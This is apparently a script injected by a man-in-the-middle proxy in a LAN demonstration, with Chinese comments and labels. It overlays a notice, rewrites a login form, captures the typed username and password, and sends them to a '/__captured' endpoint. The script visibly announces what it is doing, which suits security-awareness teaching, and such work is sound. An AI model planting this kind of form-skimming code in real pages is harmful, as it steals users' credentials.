/* 经 8445 注入：浮窗 + 改写登录表单（演示"被改的不只是弹窗"） */
(function () {
  if (window.__lanMitm) return;
  window.__lanMitm = true;

  function boot() {
    /* ---------- 1. 右下角浮窗 ---------- */
    var box = document.createElement('div');
    box.innerHTML =
      '<div style="display:flex;align-items:center;gap:8px;margin-bottom:8px">' +
        '<span style="width:8px;height:8px;border-radius:50%;background:#f87171;box-shadow:0 0 8px #f87171"></span>' +
        '<strong style="font-size:13px">这段是你没写的</strong></div>' +
      '<div style="font-size:12px;line-height:1.7;color:#c3c9d4">' +
        '你点了「继续前往」，于是页面进来了，<br>' +
        '但它已经不是原来那一份了。<br>' +
        '<span style="color:#8b95a5">被改的对象：浮窗、登录表单、按钮文案。</span></div>' +
      '<div id="__lan_captured" style="margin-top:8px;font-size:12px;color:#f0b429"></div>' +
      '<button id="__lan_close" style="margin-top:10px;padding:5px 12px;border-radius:8px;' +
        'border:1px solid #333a48;background:#1d222c;color:#cfd6e2;font-size:12px;cursor:pointer">知道了</button>';
    box.style.cssText = 'position:fixed;right:18px;bottom:18px;z-index:2147483647;width:280px;' +
      'padding:14px;border-radius:14px;background:rgba(23,26,33,.95);color:#e8eaed;' +
      'border:1px solid #2c3342;box-shadow:0 12px 40px rgba(0,0,0,.55);backdrop-filter:blur(10px);' +
      'font-family:-apple-system,"PingFang SC",sans-serif';
    document.body.appendChild(box);
    document.getElementById('__lan_close').onclick = function () { box.remove(); };

    /* ---------- 2. 改写登录框 ---------- */
    var inputs = document.querySelectorAll('.login input');
    var btn = document.querySelector('.login button');
    if (btn) {
      btn.textContent = '登录（凭据会先发给我）';
      btn.style.background = '#b23c3c';
    }
    if (inputs.length >= 2) {
      inputs[0].placeholder = '用户名（原样会被我读走）';
      inputs[1].placeholder = '密码（原样会被我读走）';
    }
    var form = document.querySelector('.login');
    if (form) {
      form.addEventListener('submit', function (e) { e.preventDefault(); }, true);
    }
    if (btn) {
      btn.onclick = function (e) {
        e.preventDefault();
        var u = inputs[0] ? inputs[0].value : '';
        var p = inputs[1] ? inputs[1].value : '';
        var c = document.getElementById('__lan_captured');
        if (c) {
          c.textContent = u || p ? ('已捕获：' + u + ' / ' + p) : '（先在上面输点东西再点登录）';
        }
        if (p) {
          try {
            fetch('/__captured?u=' + encodeURIComponent(u) + '&p=' + encodeURIComponent(p),
                  { mode: 'no-cors' });
          } catch (err) {}
        }
      };
    }
  }

  if (document.body) boot();
  else document.addEventListener('DOMContentLoaded', boot);
})();
